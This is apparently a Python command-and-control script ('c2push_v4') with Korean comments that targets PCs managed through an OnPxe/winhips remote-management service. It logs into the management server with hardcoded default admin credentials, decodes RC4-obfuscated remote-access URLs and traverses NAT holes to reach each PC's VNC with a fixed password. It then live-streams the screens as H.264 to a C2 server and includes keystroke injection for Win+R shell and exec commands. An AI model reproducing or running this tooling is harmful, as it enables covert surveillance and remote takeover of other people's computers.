#!/usr/bin/env python3
# c2push_v4.py — OnPxe 직결 좌석 → C2: RFB raw 프레임을 ffmpeg H264(fMP4)로 실시간 인코딩해
#                WebSocket으로 스트리밍하고, DocViewer 프론트가 MediaSource(MSE)로 재생.  [v4 바이너리]
#
# v4 변경사항 (스트림 와이어 효율화):
#  1. 스트림 프레임을 0xB1 바이너리 프로토콜로 전환 — base64(+33%) + 이중JSON 이스케이프 +
#     JSON AEAD 봉투(+33%) + per-frame sha256 제거 (세그먼트당 ~1.86x 팽창 → ~1.0x).
#     와이어: 0xB1 || nonce(12) || AES-256-GCM(sessionKey).Seal(frame)
#     frame: kind(1) || stream(8,LE) || seq(8,LE) || codecLen(1) || codec || payload
#     kind: 1=init(payload=ftyp+moov, codec 포함), 2=media(payload=moof+mdat, codec 없음).
#     무결성은 GCM 태그가 담당(sha256 제거 사유). 서버 main.go binStreamMagic과 명세 공유.
#  2. H264_FPS 8 → 30 (라이브 운영값 흡수) — gop=max(2,fps//2)=15로 초당 ~2 세그먼트.
#  3. LED init 게이트 (라이브 운영 로직 흡수): 새 스트림 세대의 init 세그먼트가 실제 송출
#     성공하기 전까지 LATEST["ok"]=False 유지 → 대시보드 LED가 "스트림 살아있지만 init
#     미도착" 상태를 green으로 오표시하지 않음. 송출 예외 시 False.
#
# v3 변경사항 (송출 끊김/버벅거림 개선):
#  1. 파이프라인 3분리: RFB 수신 스레드 / 인코더 공급 스레드(monotonic 고정 fps) / 송출 스레드.
#     v2는 단일 루프가 증분요청 무응답 대기(IDLE_TIMEOUT 3s)에 묶여 ffmpeg 공급이 굶고,
#     그 사이 프래그먼트 전달이 끊겨 MSE 버퍼 언더런(화면 끊김)이 발생했음.
#  2. RFB EnableContinuousUpdates(150) 지원 시 서버 푸시 모드로 전환(요청/응답 RTT 제거).
#     미지원 좌석은 자동으로 폴링 모드 폴백 + 좌석별 기억(SEAT_POLL_ONLY).
#  3. RFB/송출 두 WebSocket 모두 TCP_NODELAY — Nagle 지연(소형 요청당 ~40-200ms) 제거.
#  4. 인코더 출력 큐 상한 + 송출 지연 시 오래된 media 세그먼트 폐기(init 보존) —
#     뷰어가 느릴 때 v2는 out 리스트 무한 증가로 지연 누적/OOM 위험이 있었음.
#  5. ffmpeg 공급을 monotonic 8fps 고정(화면 정적이어도 유지 — x264 skip 프레임은 거의 0바이트라
#     대역폭 손해 없이 재생 타임라인 연속성 확보), RFB 끊김 중엔 1fps 저감.
#  6. ZLIB(6) 인코딩 광고 + 디코드(연속 zlib 스트림) — 서버가 지원하면 인바운드 대역폭 대폭 절감.
#     미지원/디코드 실패 좌석은 Raw로 자동 폴백(SEAT_NO_ZLIB).
import atexit, signal
import re as _re
import websocket, ssl, struct, time, json, threading, os, sys, base64, hashlib, subprocess, shutil, zlib
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey, X25519PublicKey
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives import hashes
from Crypto.Cipher import AES, DES

WS_URL="wss://127.0.0.1:8443/socket/v1"
AUTH_TOKEN=open('/root/c2/auth_token.txt').read().strip()
PSK=open('/root/c2/psk.txt').read().strip()
HKDF_INFO=b"c2lab-v2|ecdh-session"
PW="OnPxe"
SCALE=(int(os.environ.get("C2_ENC_SCALE") or 1280), 720)  # 인코딩 폭 — 960픽셀은 작은 플레이어에서 식별 곤란(운영 피드백) 1280 기본. 부하되면 C2_ENC_SCALE=960/480 환경변수로 축소 가능 (1920x1080 소스, 15fps)
SEATS_FILE="/root/c2/seats.json"

FFMPEG = shutil.which("ffmpeg") or "ffmpeg"
H264_FPS = int(os.environ.get("C2_H264_FPS") or 12)  # 1 vCPU 실시간성 우선(15→12fps: CPU/pipe 대역폭 20% 절감, 시간축 밀림 방지)
# 프레임 단위 세그먼트 조각화 — 초저지연 핵심. frag_keyframe은 키프레임(=GOP) 때만 mp4 조각을
# 내놓아 GOP에 비례하는 배치 지연이 생김(실측: GOP 15 = p50 1.035s). C2_FRAG_MS로 프레임
# 목표 조각화 간격(ms): 프레임 주기(12fps=83.3ms)보다 작아야 1프레임=1세그먼트 유지.
C2_FRAG_MS = int(os.environ.get("C2_FRAG_MS") or max(45, int(1000 / max(H264_FPS, 1)) - 15))
FULL_TIMEOUT = 60.0     # full/본문 수신 타임아웃(초)
POLL_IDLE = 0.7         # 폴링 모드 증분 요청 무응답 판정(초) — v2 3.0에서 단축
CONT_TIMEOUT = 2.0      # continuous 모드 서버 푸시 대기(초) — 정적 화면이면 이 간격으로 idle
USE_CONTINUOUS = os.environ.get("C2_RFB_CONTINUOUS", "0") == "1"  # OnPxe VNC 실측상 continuous 미지원(즉시 소켓 종료 + 1.45s 손실) → poll 우선 기본값
PUSHQ_MAX = 8           # 송출 대기 큐 상한(초과 시 최신 IDR 기준으로 낡은 백로그 플러시 → 지연 누적 차단)

# ---- 정체(wedge) 감지·복구 파라미터 ----
# 오탐 방지: 정적 화면/네트워크 지연을 정체로 오인하지 않도록 idle 연속 N회 후 능동 프로브로 생존 확인,
# 복구 후엔 세그먼트 seq 미증가 검증 + 좌석당 복구 한도로 무한 재연결 방지
STALL_IDLE_PROBES = 10      # 무수신 idle 연속 횟수(≈20s) 후 능동 프로브
STALL_PROBE_TIMEOUT = 3.0   # 프로브 응답 대기(초) — 무응답 시 연결 사망 판정
SEG_VERIFY_TIMEOUT = 20.0   # 복구 후 세그먼트 미송출 시 실패 판정(초)
RECOVER_LIMIT = 4           # 좌석당 정체 복구 한도(회)
RECOVER_WINDOW = 600.0      # 복구 한도 집계 윈도우(초)

def ck(): return hashlib.sha256(("c2-lab-v1|"+PSK).encode()).digest()
def seal(k,p):
    n=os.urandom(12); c=AES.new(k,AES.MODE_GCM,nonce=n); ct,t=c.encrypt_and_digest(p)
    return json.dumps({"v":1,"alg":"aes-256-gcm","n":base64.b64encode(n).decode(),"ct":base64.b64encode(ct+t).decode()})
def openenv(k,b):
    e=json.loads(b); n=base64.b64decode(e["n"]); ct=base64.b64decode(e["ct"])
    return AES.new(k,AES.MODE_GCM,nonce=n).decrypt_and_verify(ct[:-16],ct[-16:])
def seal_raw(k,p):
    """JSON/base64 봉투 없는 AEAD: nonce(12) || ct || tag(16). 서버 aeadOpenRaw와 대응."""
    n=os.urandom(12); c=AES.new(k,AES.MODE_GCM,nonce=n); ct,t=c.encrypt_and_digest(p)
    return n+ct+t
# v4 바이너리 스트림 와이어 상수 — 서버 main.go binStreamMagic/applyStreamFrameBinary와 명세 공유.
# 프레임: kind(1) || stream(8,LE) || seq(8,LE) || codecLen(1) || codec || payload
BIN_STREAM_MAGIC = 0xB1
BIN_KIND_INIT, BIN_KIND_MEDIA = 1, 2
def bin_stream_frame(kind, gen, seq, codec, payload):
    cb = codec.encode() if codec else b""
    return struct.pack("<BQQ", kind, gen, seq) + bytes([len(cb)]) + cb + payload
def bit_reverse(b): return int('{:08b}'.format(b)[::-1],2)
def vnc_auth(c,p):
    k=bytes(bit_reverse(b) for b in p.encode()[:8].ljust(8,b'\x00'))
    return DES.new(k,DES.MODE_ECB).encrypt(c[:8])+DES.new(k,DES.MODE_ECB).encrypt(c[8:16])

import urllib.request, urllib.parse, socket as _socket
CBASE = "http://198.13.42.105:80"

def _nodelay(ws):
    """websocket-client 소켓에 TCP_NODELAY (Nagle 해제). SSL/ plain 모두 setsockopt 동일."""
    try:
        s_ = getattr(ws, "sock", None)
        if s_: s_.setsockopt(_socket.IPPROTO_TCP, _socket.TCP_NODELAY, 1)
    except Exception:
        pass

def _rc4(data, key):
    if isinstance(data, str): data = data.encode()
    S = list(range(256)); j = 0
    kb = key.encode() if isinstance(key, str) else key
    for i in range(256):
        j = (j + S[i] + kb[i % len(kb)]) & 0xFF
        S[i], S[j] = S[j], S[i]
    i = j = 0; out = bytearray()
    for ch in data:
        i = (i + 1) & 0xFF; j = (j + S[i]) & 0xFF
        S[i], S[j] = S[j], S[i]
        out.append(ch ^ S[(S[i] + S[j]) & 0xFF])
    return bytes(out)

def _pxiq(obj):
    p = _rc4(json.dumps(obj, separators=(",", ":")), "RemoteHole_")
    return b"PSiq" + struct.pack("<I", len(p)) + p

def _parse_psiq(buf):
    out = []
    while len(buf) >= 8 and buf[:4] == b"PSiq":
        ln = struct.unpack("<I", buf[4:8])[0]
        if len(buf) < 8 + ln: break
        raw = buf[8:8+ln]
        try: out.append(json.loads(_rc4(raw, "RemoteHole_").decode("utf-8","replace")))
        except: out.append({})
        buf = buf[8+ln:]
    return out, buf

def _http_get(url, token=None):
    req = urllib.request.Request(url)
    req.add_header("User-Agent", "Mozilla/5.0")
    if token: req.add_header("Authorization", "Bearer " + token)
    with urllib.request.urlopen(req, timeout=20) as r:
        return json.loads(r.read().decode("utf-8","replace"))

def _http_post(url, body, token=None):
    req = urllib.request.Request(url, data=json.dumps(body).encode(), method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("User-Agent", "Mozilla/5.0")
    if token: req.add_header("Authorization", "Bearer " + token)
    with urllib.request.urlopen(req, timeout=20) as r:
        return json.loads(r.read().decode("utf-8","replace"))

def _decode_remote_url(url):
    q = url.split("query=", 1)[1]
    t = urllib.parse.unquote(q); t = base64.b64decode(t); t = _rc4(t, "www.onpxe.net")
    return json.loads(t.decode("utf-8","replace"))

def _mclient_vnc(cfg, timeout=10):
    host = cfg["mhost"]; port = int(cfg["mport"])
    ws = websocket.create_connection(f"ws://{host}:{port}", timeout=10)
    cmd4 = {"cmd":4,"UId":0,"BId":0,"ReConnectNum":0,"Token":cfg["token"],"Session":cfg["session"]}
    ws.send_binary(_pxiq(cmd4))
    buf = b""; ws.settimeout(timeout); end = time.time()+timeout; result = None
    while time.time() < end:
        try: chunk = ws.recv()
        except: break
        buf += chunk
        frames, buf = _parse_psiq(buf)
        for f in frames:
            if isinstance(f, dict) and f.get("cmd") == 5:
                result = f; break
        if result: break
    ws.close(); return result

def _transit_connect(host, port, transit, timeout=10):
    """NAT 좌석 홀(transit) 경유 연결: remote-url 재발급(세션은 4→5 1회용) → cmd=4→HoleID → ws 443 PSiq 103/104 → (ws, leftover)."""
    tk = transit.get("token")
    try:
        keyc = transit.get("keyc")
        if keyc:
            tok = _winhips_get_token()
            u = _http_get(CBASE + "/api/remote-url?key=" + urllib.parse.quote(keyc, safe=""), tok)
            cfg2 = _decode_remote_url(u["data"]["url"])
            v = _mclient_vnc(cfg2, timeout=timeout)
            tk = cfg2.get("token") or tk
        else:
            v = _mclient_vnc({"mhost": transit["mhost"], "mport": transit["mport"],
                              "token": transit["token"], "session": transit["session"]}, timeout=timeout)
        hole = v.get("HoleID") if isinstance(v, dict) else None
        if not hole:
            return None, b""
        ws = websocket.create_connection(f"ws://{host}:{port}", timeout=timeout,
                                         header=["Origin: http://198.13.42.105:8010"])
    except Exception:
        return None, b""
    try:
        ws.send_binary(_pxiq({"cmd": 103, "key": tk, "HoleID": hole}))
        buf = b""; end = time.time() + timeout; ok = False
        while time.time() < end and not ok:
            ws.settimeout(max(0.5, end - time.time()))
            try: chunk = ws.recv()
            except Exception: break
            if not chunk: break
            buf += chunk if isinstance(chunk, bytes) else chunk.encode()
            frames, buf = _parse_psiq(buf)
            for f in frames:
                if isinstance(f, dict) and f.get("cmd") == 104 and not f.get("state"):
                    ok = True; break
        if not ok:
            try: ws.close()
            except Exception: pass
            return None, b""
        return ws, buf
    except Exception:
        try: ws.close()
        except Exception: pass
        return None, b""

# ==== [v4.2 input patch] ====
INPUT_REQ = {}
INPUT_REQ_LOCK = threading.Lock()

def _rfb_input_enqueue(name, actions):
    with INPUT_REQ_LOCK:
        INPUT_REQ.setdefault(name, []).extend(actions)
# ==== end input patch ====

SEATS = {}; SEATS_LOCK = threading.Lock()
STATE_LOCK = threading.Lock()       # protects SEAT_META, SEAT_DIRS, SEAT_RESOLVE_FAILS, SEAT_*_FAIL, SEAT_LAST_RESOLVE, SEAT_GHOST_LOGGED (never nested with SEATS_LOCK)
SEAT_META = {}                      # seat_key -> live winhips row dict
REFRESH_EVENT = threading.Event()   # wakes resolve_probe_loop on RFB failure / new direct seat
PROBE_EVENT = REFRESH_EVENT         # alias for clarity
_TOK_LOCK = threading.Lock()
_WINHIPS_TOK = None
_ROSTER_DUMP_LOCK = threading.Lock()
_LAST_ROSTER_DIGEST = ""
_LAST_SEATS_DIGEST = ""
_NOTIFY_LOCK = threading.Lock()
_NOTIFY_INFLIGHT = False
_ADMIN_TOKEN = ""
SEAT_POLL_ONLY = set()             # continuous 미지원으로 확인된 좌석 → 폴링 모드 고정
SEAT_NO_ZLIB = set()               # ZLIB 디코드 실패 좌석 → Raw만 광고
SEAT_THREADS = set()                # 실행 중 좌석 스레드 — 중복 스폰 방지 (prune→재입장 레이스 방어)
SEAT_THREADS_LOCK = threading.Lock()
MAX_ACTIVE_ENCODERS = 4             # 1 vCPU 보호 + 2x2 멀티뷰 최대 4대 보장 (8→4로 CPU 포화/50초 TTFF 폭주 차단)
STREAM_TTL_SEC = 30.0               # 뷰어 keepalive(14s)의 2배 — 이탈 좌석 인코더 잔존 90s→30s 단축
SHELL_HOLD_SEC = 90.0               # [v4.5] shell/exec 키입력 전용 홀드 — stream_start 없이 보내도 RFB가 90초 유지
WINR_DIALOG_MS = 1200               # [v4.5] Win+R 대화상자 대기 (700ms → 1200ms, 로그인 지연 흡수)
STT_BY_NAME = {}                    # name -> 좌석 공유 상태(stt) 인덱스 — 인코더 상한 회수용
STT_BY_NAME_LOCK = threading.Lock()
_PROCS = set()                      # 살아있는 ffmpeg 자식 — 종료 시 일괄 정리
_PROCS_LOCK = threading.Lock()
RFB_FAIL_MIN = 15                   # 연속 연결 실패 이 횟수(초) 넘겨야 목록 fail 마킹 — 일시적 튕김(주소 회전)만으로 좌석이 뷰어 목록에서 숨겨지지 않게 함

def _kill_all_encoders():
    with _PROCS_LOCK:
        procs = list(_PROCS)
    for p in procs:
        try:
            if p.poll() is None:
                p.kill()
        except Exception:
            pass

def _on_signal_killenc(signum, frame):
    _kill_all_encoders()
    sys.exit(0)

atexit.register(_kill_all_encoders)
try:
    signal.signal(signal.SIGTERM, _on_signal_killenc)
    signal.signal(signal.SIGINT, _on_signal_killenc)
except Exception:
    pass

def _evict_oldest_encoders(agent_id):
    """동시 인코더 상한 초과 시 — 마지막 킵얼라이브(=stream_deadline)가 가장 옛날 좌석부터 회수."""
    with STT_BY_NAME_LOCK:
        live = [(nm, stt.stream_deadline) for nm, stt in STT_BY_NAME.items()
                if nm != agent_id and stt.want_stream.is_set()]
    live.sort(key=lambda kv: kv[1])
    over = len(live) + 1 - MAX_ACTIVE_ENCODERS
    for nm, _ in live[:max(0, over)]:
        stt = STT_BY_NAME.get(nm)
        if stt is not None:
            stt.want_stream.clear()
            stt.feed_wake.set()
            try: stt.close_rfb()
            except Exception: pass
            print(f"[{nm}] 인코더 상한({MAX_ACTIVE_ENCODERS}) 초과 — LRU 회수", flush=True)

def _seat_record(name):
    """좌석 레코드 조회 — 정확 일치만 허용 (타매장 동명 좌석 교차 오매칭 방지)."""
    return SEATS.get(name)
SEAT_DIRS = {}   # 좌석 주소 자산 캐시: seat_key -> {"status": "ok"/"fail", "ts": 시각}
SEAT_RESOLVE_FAILS = {}   # seat_key → 주소 해석 연속 실패 횟수
SEAT_LAST_FAIL = {}       # seat_key → 마지막 해석 실패 시각
SEAT_LAST_RESOLVE = {}    # seat_key → 해석 성공 시각
SEAT_FIRST_FAIL = {}      # seat_key → 연속 실패 시작 시각
SEAT_GHOST_LOGGED = set() # 유령 은닉 1회성 로그 가드
RESOLVE_FAIL_DROP = 2     # 이 횟수 이상 실패가 PERSIST 경과까지 지속되면 제외
RESOLVE_FAIL_PERSIST = 45 # 유령 제외 지속 시간(초) — 죽은 좌석을 1분 내 목록에서 제거
RESOLVE_RETRY_PER_TICK = 8  # 틱당 해석 실패 좌석 재시도 상한
RESOLVE_CLICK_REVAL = 120   # 클릭 시 이 시간 이상 성공 해석이 오래되었으면 강제 재해석
RESOLVE_REVAL_SEC = 120     # 좌석 재검증 간격(초)
RESOLVE_REVAL_BATCH = 24    # 한 프로브 틱의 총 해석 배치 상한
RESOLVE_PROBE_SEC = 2.5     # resolve 시 종단 TCP 생존 프루브 타임아웃(초) — 0이면 프루브 해제
SEAT_DIRS_OK_TTL = 300      # 비시청 좌석의 rfb=ok 상태 TTL(초)

def _norm_seat(nm): return _re.sub("[^0-9a-z]", "", (nm or "").lower())

def _has_seat(name):
    with SEATS_LOCK:
        return name in SEATS

def _load_admin_token():
    global _ADMIN_TOKEN
    try:
        with open("/root/c2/env.systemd", "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                s = line.strip()
                if s.startswith("ADMIN_TOKEN="):
                    _ADMIN_TOKEN = s.split("=", 1)[1].strip().strip('"').strip("'")
                    return
    except Exception:
        pass

def _notify_c2server_roster():
    global _NOTIFY_INFLIGHT
    if not _ADMIN_TOKEN:
        return
    with _NOTIFY_LOCK:
        if _NOTIFY_INFLIGHT:
            return
        _NOTIFY_INFLIGHT = True
    def _post():
        global _NOTIFY_INFLIGHT
        try:
            ctx = ssl._create_unverified_context()
            req = urllib.request.Request(
                "https://127.0.0.1:8443/admin/roster-notify",
                data=b"{}",
                method="POST",
                headers={"X-Auth-Token": _ADMIN_TOKEN, "Content-Type": "application/json"},
            )
            with urllib.request.urlopen(req, context=ctx, timeout=2) as _:
                pass
        except Exception:
            pass
        finally:
            with _NOTIFY_LOCK:
                _NOTIFY_INFLIGHT = False
    threading.Thread(target=_post, daemon=True).start()

def _winhips_login():
    cap = _http_get(CBASE + "/api/captcha")
    key = cap["data"]["key"]; q = cap["data"]["q"]
    ans = int(eval(q.split("=")[0].strip()))
    resp = _http_post(CBASE + "/api/login", {"username":"admin","password":"123123","captchaKey":key,"captchaAns":str(ans)})
    return resp.get("data", {}).get("token")

def _winhips_get_token(force=False):
    global _WINHIPS_TOK
    with _TOK_LOCK:
        if _WINHIPS_TOK and not force:
            return _WINHIPS_TOK
    tok = _winhips_login()
    with _TOK_LOCK:
        _WINHIPS_TOK = tok
    return tok

def _winhips_fetch_clients():
    for attempt in range(2):
        tok = _winhips_get_token(force=(attempt > 0))
        if not tok:
            continue
        try:
            cl = _http_get(CBASE + "/api/clients", tok)
            if isinstance(cl, dict) and cl.get("code") in (401, 403):
                continue
            data = cl.get("data")
            if isinstance(data, dict):
                for k in ("data", "list", "clients", "items"):
                    if k in data and isinstance(data[k], list):
                        data = data[k]; break
            if isinstance(data, list):
                return data, tok
        except Exception:
            if attempt == 0:
                continue
            raise
    return [], None

def _find_row_key(token, seat_key):
    """winhips /api/clients에서 seat_key의 key 찾기 — SEAT_META 우선, 정확 일치/disambiguated 지원."""
    with STATE_LOCK:
        m = SEAT_META.get(seat_key)
        if m and m.get("key"):
            return m.get("key")
    cl = _http_get(CBASE + "/api/clients", token)
    data = cl.get("data")
    if isinstance(data, dict):
        for k in ("data", "list", "clients", "items"):
            if k in data and isinstance(data[k], list): data = data[k]; break
    rows = data if isinstance(data, list) else []
    base_pc = seat_key.split("@", 1)[0]
    suffix = seat_key.split("@", 1)[1] if "@" in seat_key else ""
    for c in rows:
        if c.get("pcname") == base_pc:
            if not suffix:
                return c.get("key")
            ip = str(c.get("ip") or "")
            if ip.endswith("." + suffix):
                return c.get("key")
    return None

def _build_live_meta(raw_rows):
    """물리 장비(MAC, 없으면 ip+norm_pcname) 기준 dedupe + 동명 타매장 충돌 회피 키 생성."""
    by_phys = {}
    for c in raw_rows:
        pc = (c.get("pcname") or "").strip()
        ip = (c.get("ip") or "").strip()
        lan = (c.get("lanip") or "").strip()
        if not (pc and ip and lan):
            continue
        mac = (c.get("mac") or "").strip().lower()
        phys = ("mac:" + mac) if mac else f"ip:{ip}|{_norm_seat(pc)}"
        prev = by_phys.get(phys)
        if prev is None:
            by_phys[phys] = c
        else:
            prev_direct = (prev.get("ip") == prev.get("lanip"))
            cur_direct = (ip == lan)
            if cur_direct and not prev_direct:
                by_phys[phys] = c

    # exact pcname 충돌 검사 — 서로 다른 물리 장비가 같은 pcname 문자열을 쓸 때만 @x.y 접미사 부여
    counts = {}
    for c in by_phys.values():
        pc = (c.get("pcname") or "").strip()
        counts[pc] = counts.get(pc, 0) + 1

    meta = {}
    for c in by_phys.values():
        pc = (c.get("pcname") or "").strip()
        ip = (c.get("ip") or "").strip()
        if counts.get(pc, 0) > 1:
            parts = ip.split(".")
            tag = ".".join(parts[-2:]) if len(parts) == 4 else ip
            sk = f"{pc}@{tag}"
        else:
            sk = pc
        meta[sk] = c
    return meta

def _hot_seat_names(now_ts=None):
    if now_ts is None:
        now_ts = time.time()
    with STT_BY_NAME_LOCK:
        return {nm for nm, stt in STT_BY_NAME.items()
                if stt.want_stream.is_set() and now_ts < stt.stream_deadline}

def _resolve_seat(seat_key, keyc, token, hot_names=None):
    """주소 해석 시도 — resolve_probe_loop와 stream_start 클릭 강제 재해석의 공용 본체."""
    if hot_names is None:
        hot_names = set()
    def _record_fail(msg):
        now_f = time.time()
        drop = False
        with STATE_LOCK:
            cnt = SEAT_RESOLVE_FAILS.get(seat_key, 0) + 1
            SEAT_RESOLVE_FAILS[seat_key] = cnt
            ff = SEAT_FIRST_FAIL.setdefault(seat_key, now_f)
            SEAT_LAST_FAIL[seat_key] = now_f
            if cnt >= RESOLVE_FAIL_DROP and (now_f - ff) >= RESOLVE_FAIL_PERSIST and seat_key not in hot_names:
                drop = True
                if seat_key not in SEAT_GHOST_LOGGED:
                    SEAT_GHOST_LOGGED.add(seat_key)
                    print(f"[resolve] {seat_key} 해석 실패 지속({cnt}회, {now_f-ff:.0f}s) — 즉시 제외", flush=True)
        if drop:
            with SEATS_LOCK:
                SEATS.pop(seat_key, None)
        print(f"[resolve] {seat_key} {msg} (n={cnt})", flush=True)
        return False

    try:
        u = _http_get(CBASE + "/api/remote-url?key=" + urllib.parse.quote(keyc, safe=""), token)
        cfg = _decode_remote_url(u["data"]["url"])
        vnc = _mclient_vnc(cfg)
    except Exception as ext:
        return _record_fail(f"주소 해석 실패 {type(ext).__name__} {str(ext)[:60]}")
    la = vnc.get("LanAddr") if isinstance(vnc, dict) else None
    vp = vnc.get("VncPost") if isinstance(vnc, dict) else None
    if la is None or not vp:
        # NAT 좌석: cmd=5가 HoleID만 줌 → transit(홀) 경유로 연결
        if isinstance(vnc, dict) and vnc.get("HoleID"):
            addr = {"host": cfg["thost"], "port": int(cfg["tport"]),
                    "transit": {"keyc": keyc, "mhost": cfg["mhost"], "mport": int(cfg["mport"]),
                                "token": cfg["token"], "session": cfg["session"]}}
        else:
            return _record_fail("VNC 종단 미제공")
    else:
        addr = {"host": _socket.inet_ntoa(struct.pack("<I", la)), "port": vp}
    if RESOLVE_PROBE_SEC > 0:
        try:
            _pr = _socket.create_connection((addr["host"], addr["port"]), timeout=RESOLVE_PROBE_SEC)
            _pr.close()
        except Exception as pex:
            return _record_fail(f"종단 미도달 {addr['host']}:{addr['port']} {type(pex).__name__}")
    now_ok = time.time()
    with STATE_LOCK:
        SEAT_RESOLVE_FAILS.pop(seat_key, None)
        SEAT_FIRST_FAIL.pop(seat_key, None)
        SEAT_LAST_FAIL.pop(seat_key, None)
        SEAT_GHOST_LOGGED.discard(seat_key)
        SEAT_LAST_RESOLVE[seat_key] = now_ok
        if SEAT_DIRS.get(seat_key, {}).get("status") == "fail":
            SEAT_DIRS.pop(seat_key, None)
    with SEATS_LOCK:
        prev = SEATS.get(seat_key)
        SEATS[seat_key] = addr
    if prev != addr:
        print(f"[resolve] {seat_key} 주소 갱신 {addr['host']}:{addr['port']}", flush=True)
    return True

def dump_winhips_roster(force_notify=False):
    """SEAT_META + SEATS + SEAT_DIRS 스냅샷으로 winhips_clients.json 원자적 덤프 + c2server 푸시 알림."""
    global _LAST_ROSTER_DIGEST, _LAST_SEATS_DIGEST
    now_d = time.time()
    with _ROSTER_DUMP_LOCK:
        with SEATS_LOCK:
            seats_snap = dict(SEATS)
        with STATE_LOCK:
            meta_snap = dict(SEAT_META)
            dirs_snap = dict(SEAT_DIRS)
            blocked = {nm for nm, cnt in SEAT_RESOLVE_FAILS.items()
                       if cnt >= RESOLVE_FAIL_DROP and now_d - SEAT_FIRST_FAIL.get(nm, now_d) >= RESOLVE_FAIL_PERSIST}

        seats_payload = [{"name": nm, "host": seats_snap[nm]["host"], "port": seats_snap[nm]["port"]}
                         for nm in sorted(seats_snap)]
        seats_digest = hashlib.sha1(json.dumps(seats_payload, sort_keys=True).encode()).hexdigest()
        if seats_digest != _LAST_SEATS_DIGEST:
            try:
                stmp = SEATS_FILE + ".tmp"
                with open(stmp, "w", encoding="utf-8") as f:
                    json.dump(seats_payload, f)
                os.replace(stmp, SEATS_FILE)
                _LAST_SEATS_DIGEST = seats_digest
            except Exception:
                pass

        roster = []
        for sk in sorted(meta_snap):
            if sk in blocked or sk not in seats_snap:
                continue
            c = meta_snap[sk]
            pc = c.get("pcname") or sk
            ip = c.get("ip") or ""
            lan = c.get("lanip") or ""
            _sd = dirs_snap.get(sk)
            _has_tr = bool((seats_snap.get(sk) or {}).get("transit"))
            roster.append({
                "pcname": pc, "seat_key": sk, "ip": ip, "lanip": lan,
                "mac": c.get("mac") or "", "state": c.get("state"),
                "gamenames": str(c.get("gamenames") or ""),
                "gamelist": str(c.get("gamelist") or ""),
                "uptime": c.get("uptime"),
                "direct": bool(ip and ip == lan),
                "transit": _has_tr,
                "agent_id": "onpxe-" + sk,
                "streamable": bool(pc and ((ip and ip == lan) or _has_tr)),
                "rfb": ({"status": _sd.get("status"), "ts": _sd.get("ts")} if _sd else None),
            })

        digest = hashlib.sha1(json.dumps(roster, sort_keys=True, ensure_ascii=False).encode()).hexdigest()
        out_path = "/root/c2/tools/winhips_clients.json"
        need_write = force_notify or (digest != _LAST_ROSTER_DIGEST) or (not os.path.exists(out_path))
        if need_write:
            try:
                os.makedirs("/root/c2/tools", exist_ok=True)
                tmp = out_path + ".tmp"
                with open(tmp, "w", encoding="utf-8") as f:
                    json.dump({"clients": roster, "updated_at": int(now_d)}, f, ensure_ascii=False)
                os.replace(tmp, out_path)
                _LAST_ROSTER_DIGEST = digest
                _notify_c2server_roster()
            except Exception as e:
                print(f"[refresh] roster dump ERR {type(e).__name__}: {str(e)[:60]}", flush=True)

def roster_sync_once():
    """빠른 목록 동기화(VNC 프로브 없음, ~150ms): 퇴장 좌석 즉시 정리 + 신규 직결 좌석 프로브 기상."""
    try:
        raw_rows, _tok = _winhips_fetch_clients()
        if not raw_rows:
            return 0
        live_meta = _build_live_meta(raw_rows)
        now_s = time.time()
        hot = _hot_seat_names(now_s)

        with STATE_LOCK:
            SEAT_META.clear()
            SEAT_META.update(live_meta)
            # 퇴장 좌석 상태 정리 (시청 중 좌석 제외)
            stale_keys = [k for k in set(SEAT_DIRS) | set(SEAT_RESOLVE_FAILS) | set(SEAT_FIRST_FAIL) | set(SEAT_LAST_FAIL) | set(SEAT_LAST_RESOLVE)
                          if k not in live_meta and k not in hot]
            for k in stale_keys:
                SEAT_DIRS.pop(k, None)
                SEAT_RESOLVE_FAILS.pop(k, None)
                SEAT_FIRST_FAIL.pop(k, None)
                SEAT_LAST_FAIL.pop(k, None)
                SEAT_LAST_RESOLVE.pop(k, None)
                SEAT_GHOST_LOGGED.discard(k)
            # 비시청 좌석의 낡은 rfb=ok TTL 만료
            exp_ok = [k for k, v in SEAT_DIRS.items()
                      if v.get("status") == "ok" and k not in hot and (now_s - v.get("ts", 0.0)) > SEAT_DIRS_OK_TTL]
            for k in exp_ok:
                SEAT_DIRS.pop(k, None)

        with SEATS_LOCK:
            dropped = [k for k in list(SEATS) if k not in live_meta and k not in hot]
            for k in dropped:
                SEATS.pop(k, None)
            have_seats = set(SEATS)

        if dropped:
            print(f"[roster] 퇴장 좌석 제거 {len(dropped)}대: {sorted(dropped)[:12]}", flush=True)

        dump_winhips_roster()

        need_probe = any((c.get("ip") and c.get("ip") == c.get("lanip") and sk not in have_seats)
                         for sk, c in live_meta.items())
        if need_probe:
            PROBE_EVENT.set()
        return len(live_meta)
    except Exception as e:
        print(f"[roster] ERR {type(e).__name__}: {str(e)[:80]}", flush=True)
        return 0

def resolve_probe_once():
    """느린 VNC 주소 해석/생존 프로브 워커 — 목록 동기화와 완전 분리. NAT 좌석은 스킵."""
    try:
        tok = _winhips_get_token()
        if not tok:
            return 0
        now_t = time.time()
        hot = _hot_seat_names(now_t)
        with SEATS_LOCK:
            have = set(SEATS)
        with STATE_LOCK:
            meta_snap = dict(SEAT_META)
            dirs_snap = dict(SEAT_DIRS)
            fails_snap = dict(SEAT_RESOLVE_FAILS)
            last_fail_snap = dict(SEAT_LAST_FAIL)
            last_res_snap = dict(SEAT_LAST_RESOLVE)

        # 직결(ip == lanip) + NAT(transit 홀 경유) 좌석 프로브
        direct = [(sk, c) for sk, c in meta_snap.items()
                  if c.get("ip") and c.get("lanip") and sk not in hot]
        if not direct:
            return 0

        failing = sorted([sk for sk, _ in direct if sk in fails_snap],
                         key=lambda k: last_fail_snap.get(k, 0.0))[:RESOLVE_RETRY_PER_TICK]
        failing_set = set(failing)

        candidates = []
        for sk, c in direct:
            st_status = dirs_snap.get(sk, {}).get("status")
            stale_res = (now_t - last_res_snap.get(sk, 0.0)) > RESOLVE_REVAL_SEC
            if sk not in have or st_status == "fail" or sk in failing_set or stale_res:
                candidates.append((sk, c))

        # 미시도(0) 최우선, 그 다음 오래된 시도 순으로 정렬 후 배치 상한 적용
        candidates.sort(key=lambda item: max(last_fail_snap.get(item[0], 0.0), last_res_snap.get(item[0], 0.0)))
        batch = candidates[:RESOLVE_REVAL_BATCH]
        if not batch:
            return 0

        ok_cnt = 0
        ok_lock = threading.Lock()
        def _one(sk, c):
